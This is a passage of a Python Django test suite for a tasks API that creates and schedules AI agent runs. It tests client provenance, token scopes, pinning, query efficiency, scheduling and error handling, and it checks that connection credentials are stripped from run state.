                ARRAY_APP_CLIENT_ID_DEV,
                TaskClientProvenance.POSTHOG_WEB,
                TaskClientProvenance.POSTHOG_WEB,
            ),
        ]
    )
    def test_oauth_task_creation_records_trusted_client_provenance(
        self,
        _name: str,
        client_id: str,
        header: TaskClientProvenance | None,
        expected: TaskClientProvenance,
    ) -> None:
        client = self._oauth_client(client_id)
        request_headers: dict[str, Any] = {}
        if header:
            request_headers["HTTP_X_POSTHOG_CLIENT_PROVENANCE"] = header

        response = client.post(
            "/api/projects/@current/tasks/",
            {"title": "Client task", "description": "Created in a first-party client"},
            format="json",
            **request_headers,
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task = Task.objects.get(id=response.json()["id"])
        self.assertEqual(task.client_provenance, expected)
        self.assertEqual(response.json()["client_provenance"], expected)
        self.assertEqual(task.last_client, expected)
        self.assertEqual(response.json()["last_client"], expected)

    @parameterized.expand(
        [
            ("session", None, None),
            ("other_oauth", "untrusted-client", "task:read task:write"),
            ("server_token", ARRAY_APP_CLIENT_ID_DEV, "task:read task:write internal_run:read"),
        ]
    )
    def test_task_creation_without_trusted_desktop_oauth_fails_closed(
        self, _name: str, client_id: str | None, scope: str | None
    ) -> None:
        client = self.client if client_id is None else self._oauth_client(client_id, scope=scope or "")

        response = client.post(
            "/api/projects/@current/tasks/",
            {"title": "Other task", "description": "Not created in Desktop"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertIsNone(Task.objects.get(id=response.json()["id"]).client_provenance)

    @parameterized.expand(
        [
            (Task.OriginProduct.SLACK,),
            (Task.OriginProduct.SIGNAL_REPORT,),
        ]
    )
    def test_desktop_access_cannot_change_existing_task_provenance(self, origin_product: Task.OriginProduct):
        task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="Slack task",
            description="Created from Slack",
            origin_product=origin_product,
        )
        client = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV)

        self.assertEqual(client.get(f"/api/projects/@current/tasks/{task.id}/").status_code, status.HTTP_200_OK)
        response = client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"client_provenance": TaskClientProvenance.POSTHOG_DESKTOP},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertIsNone(task.client_provenance)

    def test_pin_state_is_persisted_per_user(self):
        task = self.create_task()

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/pin/", {"pinned": True}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json(), {"task_id": str(task.id), "pinned": True})
        self.assertTrue(TaskPin.objects.filter(user=self.user, task=task).exists())

        response = self.client.get("/api/projects/@current/tasks/pinned/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json(), {"task_ids": [str(task.id)]})

        other_user = self.create_organization_user()
        self.client.force_authenticate(other_user)
        response = self.client.get("/api/projects/@current/tasks/pinned/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json(), {"task_ids": []})

    def test_setting_pin_state_is_idempotent(self):
        task = self.create_task()
        url = f"/api/projects/@current/tasks/{task.id}/pin/"

        self.client.post(url, {"pinned": True}, format="json")
        self.assertEqual(TaskPin.objects.filter(user=self.user, task=task).count(), 1)

        response = self.client.post(url, {"pinned": False}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertFalse(TaskPin.objects.filter(user=self.user, task=task).exists())

    def test_cannot_pin_invisible_task(self):
        other_user = self.create_organization_user()
        task = self.create_task(created_by=other_user)

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/pin/", {"pinned": True}, format="json")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_pins_are_team_scoped_and_hidden_after_task_deletion(self):
        task = self.create_task()
        self.client.post(f"/api/projects/@current/tasks/{task.id}/pin/", {"pinned": True}, format="json")
        task.deleted = True
        task.save(update_fields=["deleted"])

        response = self.client.get("/api/projects/@current/tasks/pinned/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json(), {"task_ids": []})

        other_organization = Organization.objects.create(name="Other Org")
        other_team = Team.objects.create(organization=other_organization, name="Other Team")
        other_task = Task.objects.create(
            team=other_team,
            created_by=self.user,
            title="Other team task",
            description="Not visible here",
            origin_product=Task.OriginProduct.USER_CREATED,
        )
        response = self.client.post(
            f"/api/projects/@current/tasks/{other_task.id}/pin/", {"pinned": True}, format="json"
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_list_tasks(self):
        self.create_task("Task 1")
        self.create_task("Task 2")

        response = self.client.get("/api/projects/@current/tasks/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data["results"]), 2)
        task_titles = [t["title"] for t in data["results"]]
        self.assertIn("Task 1", task_titles)
        self.assertIn("Task 2", task_titles)

    @parameterized.expand([("id_jag_token",), ("connection_forwarding_for_an_id_jag_token",)])
    def test_id_jag_token_can_read_tasks_but_not_run_one(self, caller):
        task = self.create_task("Task 1")
        headers: dict[str, str] = {}
        if caller == "id_jag_token":
            client = APIClient()
            token = id_jag_access_token(self.user, self.organization, "task:read task:write")
            client.credentials(HTTP_AUTHORIZATION=f"Bearer {token}")
        else:
            client = self._oauth_client("connection-client")
            headers = {ID_JAG_ORIGIN_HEADER: "1"}

        listed = client.get(f"/api/projects/{self.team.id}/tasks/", headers=headers)
        run = client.post(f"/api/projects/{self.team.id}/tasks/{task.id}/run/", {}, format="json", headers=headers)

        self.assertEqual(listed.status_code, status.HTTP_200_OK, listed.content)
        self.assertEqual([row["id"] for row in listed.json()["results"]], [str(task.id)])
        self.assertEqual(run.status_code, status.HTTP_403_FORBIDDEN, run.content)
        self.assertEqual(run.json()["detail"], ID_JAG_CANNOT_WRITE_TASKS)
        self.assertFalse(TaskRun.objects.filter(task=task).exists())

    @parameterized.expand(
        [
            ("default_full", None, True),
            ("basic_false_full", "false", True),
            ("basic_true_summary", "true", False),
        ]
    )
    def test_list_basic_omits_description(self, _name, basic_param, expect_description):
        self.create_task("Task 1")

        url = "/api/projects/@current/tasks/"
        if basic_param is not None:
            url += f"?basic={basic_param}"
        response = self.client.get(url)
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        row = response.json()["results"][0]
        if expect_description:
            self.assertEqual(row["description"], "Test Description")
            self.assertNotIn("description_preview", row)
        else:
            self.assertNotIn("description", row)
            self.assertEqual(row["description_preview"], "Test Description")

    def test_basic_description_preview_is_truncated(self):
        self.create_task("Long", description="x" * 1500)

        response = self.client.get("/api/projects/@current/tasks/?basic=true")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        row = response.json()["results"][0]
        self.assertNotIn("description", row)
        self.assertEqual(row["description_preview"], "x" * 1000)

    def test_basic_list_reads_only_a_slice_of_the_description(self):
        self.create_task("Long", description="x" * 1500)

        with CaptureQueriesContext(connection) as ctx:
            response = self.client.get("/api/projects/@current/tasks/?basic=true")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["results"][0]["description_preview"], "x" * TASK_DESCRIPTION_PREVIEW_LENGTH)
        task_selects = [
            query["sql"]
            for query in ctx.captured_queries
            if 'FROM "posthog_task"' in query["sql"] and "COUNT(" not in query["sql"]
        ]
        self.assertEqual(len(task_selects), 1)
        self.assertIn("SUBSTRING", task_selects[0])
        self.assertEqual(task_selects[0].count('"posthog_task"."description"'), 1)

    def test_list_tasks_includes_latest_run(self):
        task1 = self.create_task("Task 1")
        task2 = self.create_task("Task 2")

        # Create runs for task1
        TaskRun.objects.create(task=task1, team=self.team, status=TaskRun.Status.QUEUED)
        run1_latest = TaskRun.objects.create(task=task1, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        # Task2 has no runs

        response = self.client.get("/api/projects/@current/tasks/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data["results"]), 2)

        # Find task1 and task2 in results
        task1_data = next((t for t in data["results"] if t["id"] == str(task1.id)), None)
        task2_data = next((t for t in data["results"] if t["id"] == str(task2.id)), None)

        self.assertIsNotNone(task1_data)
        self.assertIsNotNone(task2_data)
        assert task1_data is not None  # Type narrowing
        assert task2_data is not None  # Type narrowing

        # task1 should have latest_run populated
        self.assertIn("latest_run", task1_data)
        self.assertIsNotNone(task1_data["latest_run"])
        self.assertEqual(task1_data["latest_run"]["id"], str(run1_latest.id))
        self.assertEqual(task1_data["latest_run"]["status"], "in_progress")

        # task2 should have latest_run as None
        self.assertIn("latest_run", task2_data)
        self.assertIsNone(task2_data["latest_run"])

    def test_list_tasks_latest_run_no_per_task_query(self):
        url = "/api/projects/@current/tasks/"
        task1 = self.create_task("Task 1")
        TaskRun.objects.create(task=task1, team=self.team, status=TaskRun.Status.QUEUED)
        TaskRun.objects.create(task=task1, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        # Warm the request first so one-time auth/access-control queries don't skew the count.
        self.client.get(url)
        with CaptureQueriesContext(connection) as ctx:
            response = self.client.get(url)
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        baseline = len(ctx.captured_queries)

        # Add a second task with multiple runs; the query count must stay constant.
        task2 = self.create_task("Task 2")
        TaskRun.objects.create(task=task2, team=self.team, status=TaskRun.Status.QUEUED)
        TaskRun.objects.create(task=task2, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        TaskRun.objects.create(task=task2, team=self.team, status=TaskRun.Status.COMPLETED)

        with self.assertNumQueries(baseline):
            response = self.client.get(url)
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(len(response.json()["results"]), 2)

    def test_list_tasks_latest_run_fetches_only_one_run_per_task(self):
        task = self.create_task("Run-heavy task")
        for _ in range(5):
            TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.QUEUED)
        latest_run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        with CaptureQueriesContext(connection) as ctx:
            response = self.client.get("/api/projects/@current/tasks/?limit=1")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["results"][0]["latest_run"]["id"], str(latest_run.id))

        # Latest runs must come from one page-scoped DISTINCT ON query, not a correlated
        # subquery that runs against posthog_task_run for every task row.
        task_run_sql = "\n".join(query["sql"] for query in ctx.captured_queries)
        self.assertIn('FROM "posthog_task_run"', task_run_sql)
        self.assertIn('DISTINCT ON ("posthog_task_run"."task_id")', task_run_sql)
        self.assertNotIn('AS "_latest_run_id"', task_run_sql)

    def test_latest_run_tiebreaks_by_id(self):
        task = self.create_task("Tie-break task")
        created_at = django_timezone.now()
        older_run_id = uuid.UUID("00000000-0000-0000-0000-000000000001")
        latest_run_id = uuid.UUID("00000000-0000-0000-0000-000000000002")
        TaskRun.objects.create(
            id=older_run_id,
            task=task,
            team=self.team,
            status=TaskRun.Status.QUEUED,
            created_at=created_at,
        )
        TaskRun.objects.create(
            id=latest_run_id,
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            created_at=created_at,
        )

        list_response = self.client.get("/api/projects/@current/tasks/?limit=1")
        detail_response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")

        self.assertEqual(list_response.status_code, status.HTTP_200_OK)
        self.assertEqual(detail_response.status_code, status.HTTP_200_OK)
        self.assertEqual(list_response.json()["results"][0]["latest_run"]["id"], str(latest_run_id))
        self.assertEqual(detail_response.json()["latest_run"]["id"], str(latest_run_id))

    def test_latest_run_ignores_mismatched_run_team(self):
        task = self.create_task("Team-scoped latest run")
        other_team = Team.objects.create(organization=self.organization, name="Other Team")
        valid_run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.QUEUED)
        TaskRun.objects.create(task=task, team=other_team, status=TaskRun.Status.IN_PROGRESS)

        list_response = self.client.get("/api/projects/@current/tasks/?limit=1")
        detail_response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")

        self.assertEqual(list_response.status_code, status.HTTP_200_OK)
        self.assertEqual(detail_response.status_code, status.HTTP_200_OK)
        self.assertEqual(list_response.json()["results"][0]["latest_run"]["id"], str(valid_run.id))
        self.assertEqual(detail_response.json()["latest_run"]["id"], str(valid_run.id))

    def test_list_tasks_stage_filter_uses_exists_without_distinct(self):
        matching_task = self.create_task("Matching stage")
        other_task = self.create_task("Other stage")
        TaskRun.objects.create(task=matching_task, team=self.team, stage="building")
        TaskRun.objects.create(task=other_task, team=self.team, stage="planning")

        response = self.client.get("/api/projects/@current/tasks/?stage=building&limit=1")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["count"], 1)
        self.assertEqual(response.json()["results"][0]["id"], str(matching_task.id))

        query_sql = str(
            tasks_facade._list_tasks_queryset(
                self.team.id,
                self.user.id,
                filters={"stage": "building"},
            ).query
        ).upper()
        self.assertIn("EXISTS", query_sql)
        self.assertNotIn("SELECT DISTINCT", query_sql)

    def test_list_tasks_hog_flow_id_filter(self):
        hog_flow_id = uuid.uuid4()
        workflow_task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="Workflow task",
            description="Test Description",
            origin_product=Task.OriginProduct.WORKFLOW,
            hog_flow_id=hog_flow_id,
        )
        self.create_task("Unrelated task")

        response = self.client.get(f"/api/projects/@current/tasks/?hog_flow_id={hog_flow_id}")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["count"], 1)
        self.assertEqual(response.json()["results"][0]["id"], str(workflow_task.id))

    def test_list_tasks_count_matches_queryset(self):
        for i in range(4):
            self.create_task(f"Task {i}")

        with CaptureQueriesContext(connection) as ctx:
            response = self.client.get("/api/projects/@current/tasks/?limit=2")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["count"], 4)
        self.assertEqual(len(response.json()["results"]), 2)
        self.assertIsNotNone(response.json()["next"])
        self.assertTrue(any("COUNT(" in query["sql"].upper() for query in ctx.captured_queries))

    @patch.object(object_storage, "get_presigned_url", return_value="https://signed.example/log")
    def test_list_tasks_per_row_work_bounded_to_page(self, mock_presign):
        page_size = 50
        for i in range(page_size + 5):
            task = self.create_task(f"Task {i}")
            TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/?limit={page_size}")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(len(response.json()["results"]), page_size)
        self.assertLessEqual(mock_presign.call_count, page_size)

    def test_retrieve_task(self):
        task = self.create_task("Test Task")

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(data["title"], "Test Task")
        self.assertEqual(data["description"], "Test Description")

    def test_retrieve_task_with_latest_run(self):
        task = self.create_task("Test Task")

        _run1 = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.QUEUED,
        )

        run2 = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertIn("latest_run", data)
        self.assertIsNotNone(data["latest_run"])
        self.assertEqual(data["latest_run"]["id"], str(run2.id))
        self.assertEqual(data["latest_run"]["status"], "in_progress")

    def test_retrieve_task_without_runs(self):
        task = self.create_task("Test Task")

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertIn("latest_run", data)
        self.assertIsNone(data["latest_run"])

    def test_run_response_excludes_connection_credentials_from_state(self):
        task = self.create_task("Safe state")
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={
                "mode": "interactive",
                "claude_model_access": "own-subscription",
                "sandbox_connect_token": "secret-token",
                "sandbox_url": "https://sandbox.example.com",
                "pending_dispatch": {"user_id": self.user.id},
                # Slack delivery routing the sandbox agent reads back over this endpoint.
                "slack_artifact_delivery": "canvas_file",
                "slack_chart_delivery": True,
            },
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(
            response.json()["state"],
            {
                "mode": "interactive",
                "claude_model_access": "own-subscription",
                "slack_artifact_delivery": "canvas_file",
                "slack_chart_delivery": True,
            },
        )

    @parameterized.expand([("mobile", True), ("web", False), ("", False)])
    def test_create_task(self, platform: str, mobile_origin: bool):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "New Task",
                "description": "New Description",
                "origin_product": "user_created",
                "repository": "posthog/posthog",
            },
            format="json",
            HTTP_X_POSTHOG_CLIENT_PLATFORM=platform,
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)

        data = response.json()
        self.assertEqual(data["title"], "New Task")
        self.assertEqual(data["description"], "New Description")
        self.assertEqual(data["repository"], "posthog/posthog")
        self.assertEqual(data["repositories"], ["posthog/posthog"])
        self.assertEqual(data["runtime"], Task.Runtime.ACP)
        self.assertIsNone(data["latest_run"])

        self.assertIs((Task.objects.get(id=data["id"]).state or {})["created_on_mobile"], mobile_origin)

    @parameterized.expand([False, True])
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_task_can_start_first_run(self, null_hints, mock_workflow, _mock_internal_team):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Delegated task",
                "description": "Complete the delegated work",
                "repository": "posthog/posthog",
                "branch": "existing-branch",
                "start_run": True,
                **(
                    dict.fromkeys(
                        [
                            "runtime_adapter",
                            "model",
                            "reasoning_effort",
                            "sandbox_environment_id",
                            "custom_image_id",
                            "initial_permission_mode",
                            "pending_user_message",
                        ]
                    )
                    if null_hints
                    else {}
                ),
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task = Task.objects.get(id=response.json()["id"])
        run = task.runs.get()
        self.assertEqual(response.json()["latest_run"]["id"], str(run.id))
        self.assertEqual(run.branch, "existing-branch")
        self.assertEqual(run.state["mode"], "background")
        self.assertEqual(run.state["run_source"], "agent")
        self.assertEqual(mock_workflow.call_args.kwargs["posthog_mcp_scopes"], "read_only")

    @parameterized.expand([(True, False), (True, True), (False, False), (False, True)])
    @time_machine.travel("2026-09-18T12:00:00Z", tick=False)
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_schedule_task_run(self, combined_create, explicit_model, mock_workflow, _mock_internal_team):
        update_team_ai_run_preferences(self.team.id, runtime_adapter="codex", model="gpt-5.5", reasoning_effort="high")
        task = self.create_task()
        url = "/api/projects/@current/tasks/" if combined_create else f"/api/projects/@current/tasks/{task.id}/run/"
        payload: dict[str, str | bool] = {
            "scheduled_at": "2026-09-19T12:00:00",
            "branch": "main",
            "pending_user_message": "Check the result after more data arrives.",
            "run_source": "agent",
        }
        if combined_create:
            payload.update(description="Check the result", start_run=True)
        if explicit_model:
            payload.update(model="claude-sonnet-4-6", reasoning_effort="medium")
        response = self.client.post(url, payload, format="json")

        assert response.status_code == (201 if combined_create else 200), response.json()
        assert "run_error" not in response.json()
        if not combined_create:
            assert response.json()["run"]["id"] == response.json()["latest_run"]["id"]
        run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert run.status == TaskRun.Status.NOT_STARTED
        assert run.queued_at is None
        assert run.branch == "main"
        assert response.json()["latest_run"]["scheduled_at"] == "2026-09-19T12:00:00Z"
        assert run.state["model"] == ("claude-sonnet-4-6" if explicit_model else "gpt-5.5")
        assert run.state["runtime_adapter"] == ("claude" if explicit_model else "codex")
        assert run.state["reasoning_effort"] == ("medium" if explicit_model else "high")
        assert run.state["pending_user_message"] == payload["pending_user_message"]
        assert not TaskWorkflowDispatch.objects.for_team(self.team.id).filter(task_run=run).exists()
        mock_workflow.assert_not_called()

        assert materialize_due_scheduled_task_runs(100) == 0
        update_team_ai_run_preferences(self.team.id, runtime_adapter="codex", model="gpt-5.5", reasoning_effort="low")
        with time_machine.travel("2026-09-19T12:00:00Z", tick=False):
            assert materialize_due_scheduled_task_runs(100) == 1
            assert materialize_due_scheduled_task_runs(100) == 0
        run.refresh_from_db()
        assert run.status == TaskRun.Status.QUEUED
        assert run.state["reasoning_effort"] == ("medium" if explicit_model else "high")
        dispatch = TaskWorkflowDispatch.objects.for_team(self.team.id).get(task_run=run)
        assert dispatch.payload["user_id"] == self.user.id
        assert dispatch.payload["posthog_mcp_scopes"] == "read_only"

    @time_machine.travel("2026-09-18T12:00:00Z", tick=False)
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_schedule_after_a_failure_returns_the_cleared_status(self, _mock_workflow, _mock_internal_team) -> None:
        task = self.create_task()
        TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.FAILED,
            error_message="boom",
            created_at=django_timezone.now() - timedelta(hours=1),
        )
        Task.objects.filter(pk=task.pk).update(
            status=Task.Status.IDLE, status_reason=Task.StatusReason.UNEXPECTED_FAILURE, status_detail="boom"
        )

        with self.captureOnCommitCallbacks(execute=True):
            response = self.client.post(
                f"/api/projects/@current/tasks/{task.id}/run/",
                {"scheduled_at": "2026-09-19T12:00:00", "pending_user_message": "Retry later.", "run_source": "agent"},
                format="json",
            )

        assert response.status_code == 200, response.json()
        body = response.json()
        assert (body["status"], body["status_reason"], body["status_detail"]) == ("idle", None, None)

    @parameterized.expand(
        [
            ("before_expiry", "2026-10-17T23:59:59Z", True, True),
            ("at_expiry", "2026-10-18T00:00:00Z", True, False),
            ("after_expiry", "2026-10-18T12:00:00Z", True, False),
            ("missing_file", "2026-09-19T12:00:00Z", False, False),
        ]
    )
    @time_machine.travel("2026-09-18T12:00:00Z", tick=False)
    @patch("posthog.storage.object_storage.tag")
    @patch("posthog.storage.object_storage.head_object_strict")
    def test_schedule_checks_attachment_lifetime(
        self, name: str, scheduled_at: str, exists: bool, allowed: bool, head: MagicMock, tag: MagicMock
    ) -> None:
        task = self.create_task()
        artifact = build_task_artifact_entry(
            artifact_id="artifact-123",
            name="spec.pdf",
            artifact_type="user_attachment",
            source="user_attachment",
            size=4096,
            content_type="application/pdf",
            storage_path=f"tasks/artifacts/team_{self.team.id}/task_{task.id}/staged/artifact-123/spec.pdf",
        )
        cache_task_staged_artifact(task, artifact)
        head.return_value = {"LastModified": datetime(2026, 9, 18, tzinfo=UTC)} if exists else None
        transaction_depth = len(connection.atomic_blocks)
        tag.side_effect = lambda *_args: self.assertEqual(len(connection.atomic_blocks), transaction_depth)

        with self.captureOnCommitCallbacks(execute=True):
            response = self.client.post(
                f"/api/projects/{self.team.id}/tasks/{task.id}/run/",
                {"scheduled_at": scheduled_at, "pending_user_artifact_ids": ["artifact-123"]},
                format="json",
            )

        if allowed:
            assert response.status_code == status.HTTP_200_OK, response.json()
            run = TaskRun.objects.get(task=task)
            assert run.status == TaskRun.Status.NOT_STARTED
            assert run.artifacts == [artifact]
            tag.assert_called_once_with(artifact["storage_path"], {"ttl_days": "30", "team_id": str(self.team.id)})
            assert get_task_staged_artifacts(task, ["artifact-123"]) == ([], ["artifact-123"])
        else:
            assert response.status_code == status.HTTP_400_BAD_REQUEST, response.json()
            assert response.json()["attr"] == "scheduled_at"
            assert not TaskRun.objects.filter(task=task).exists()
            assert get_task_staged_artifacts(task, ["artifact-123"]) == ([artifact], [])
            tag.assert_not_called()
        assert not TaskWorkflowDispatch.objects.for_team(self.team.id).filter(task_run__task=task).exists()

    @parameterized.expand([("retention",), ("partial_retention",), ("manifest",), ("cache",)])
    @time_machine.travel("2026-09-18T12:00:00Z", tick=False)
    @patch("posthog.storage.object_storage.tag")
    @patch("posthog.storage.object_storage.head_object_strict")
    def test_schedule_attachment_setup_failure(self, failure: str, head: MagicMock, tag: MagicMock) -> None:
        task = self.create_task()
        artifact = build_task_artifact_entry(
            artifact_id="artifact-123",
            name="spec.pdf",
            artifact_type="user_attachment",
            source="user_attachment",
            size=4096,
            content_type="application/pdf",
            storage_path=f"tasks/artifacts/team_{self.team.id}/task_{task.id}/staged/artifact-123/spec.pdf",
        )
        cache_task_staged_artifact(task, artifact)
        head.return_value = {"LastModified": django_timezone.now()}
        artifact_ids = ["artifact-123"]
        if failure == "partial_retention":
            second_artifact = {**artifact, "id": "artifact-456", "storage_path": artifact["storage_path"] + "-second"}
            cache_task_staged_artifact(task, second_artifact)
            artifact_ids.append("artifact-456")
        payload = {"scheduled_at": "2026-09-19T12:00:00Z", "pending_user_artifact_ids": artifact_ids}
        url = f"/api/projects/{self.team.id}/tasks/{task.id}/run/"

        if failure == "cache":
            with (
                patch.object(get_tasks_cache(), "delete_many", side_effect=RuntimeError("Cache unavailable")),
                self.captureOnCommitCallbacks(execute=True),
            ):
                response = self.client.post(url, payload, format="json")
            assert response.status_code == status.HTTP_200_OK, response.json()
            assert TaskRun.objects.get(task=task).artifacts == [artifact]
        else:
            failure_path = (
                "posthog.storage.object_storage.tag"
                if failure in ("retention", "partial_retention")
                else "products.tasks.backend.facade.api._save_artifact_manifest"
            )
            with (
                patch(
                    failure_path,
                    side_effect=[None, RuntimeError("Attachment setup failed")]
                    if failure == "partial_retention"
                    else RuntimeError("Attachment setup failed"),
                ),
                self.captureOnCommitCallbacks(execute=True),
            ):
                response = self.client.post(url, payload, format="json")
            assert response.status_code == status.HTTP_500_INTERNAL_SERVER_ERROR
            assert not TaskRun.objects.filter(task=task).exists()
            assert not TaskWorkflowDispatch.objects.for_team(self.team.id).filter(task_run__task=task).exists()
            assert get_task_staged_artifacts(task, ["artifact-123"]) == ([artifact], [])

            with self.captureOnCommitCallbacks(execute=True):
                response = self.client.post(url, payload, format="json")
            assert response.status_code == status.HTTP_200_OK, response.json()
            assert TaskRun.objects.filter(task=task).count() == 1

    @time_machine.travel("2026-09-18T12:00:00Z", tick=False)
    @patch("products.tasks.backend.facade.api._idling_warm_run_for_task")
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_schedule_resume_keeps_model_without_reusing_warm_run(self, mock_workflow, mock_warm):
        task = self.create_task()
        previous_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            state={"runtime_adapter": "codex", "model": "gpt-5.5", "reasoning_effort": "high"},
        )
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"resume_from_run_id": str(previous_run.id), "scheduled_at": "2026-09-19T12:00:00Z"},
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK, response.json()
        run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert run.status == TaskRun.Status.NOT_STARTED
        assert run.state["resume_from_run_id"] == str(previous_run.id)
        assert run.state["model"] == "gpt-5.5"
        assert run.state["reasoning_effort"] == "high"
        mock_warm.assert_not_called()
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch(
        "products.tasks.backend.temporal.client.execute_task_processing_workflow",
        side_effect=RuntimeError("workflow unavailable"),
    )
    def test_create_task_returns_run_error_when_first_run_cannot_start(self, _mock_workflow, _mock_internal_team):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"title": "Delegated task", "description": "Complete the delegated work", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertEqual(response.json()["run_error"], "Failed to start task workflow.")
        self.assertTrue(Task.objects.filter(id=response.json()["id"]).exists())
        self.assertIsNotNone(response.json()["latest_run"])

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_task_returns_run_error_when_temporal_marks_run_failed(self, mock_workflow, _mock_internal_team):
        internal_error = 'Failed client connect: tonic::transport::Error(ConnectError("tcp", 127.0.0.1:7233))'

        def fail_run(**kwargs):
            TaskRun.objects.filter(id=kwargs["run_id"]).update(
                status=TaskRun.Status.FAILED, error_message=internal_error
            )

        mock_workflow.side_effect = fail_run
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"title": "Delegated task", "description": "Complete the delegated work", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertEqual(response.json()["run_error"], "Failed to start task workflow.")
        self.assertNotIn("127.0.0.1", response.json()["run_error"])

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.presentation.views.api.tasks_facade.run_task", side_effect=RuntimeError("failed"))
    def test_create_task_returns_created_task_when_run_creation_raises(self, _mock_run_task, _mock_internal_team):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"title": "Delegated task", "description": "Complete the delegated work", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertEqual(response.json()["run_error"], "Failed to create task run.")
        self.assertEqual(Task.objects.filter(title="Delegated task").count(), 1)

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    def test_create_task_validates_first_run_payload(self, _mock_internal_team):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"description": "Invalid model", "model": "unknown-model", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertFalse(Task.objects.filter(description="Invalid model").exists())

        response = self.client.post(
            "/api/projects/@current/tasks/",
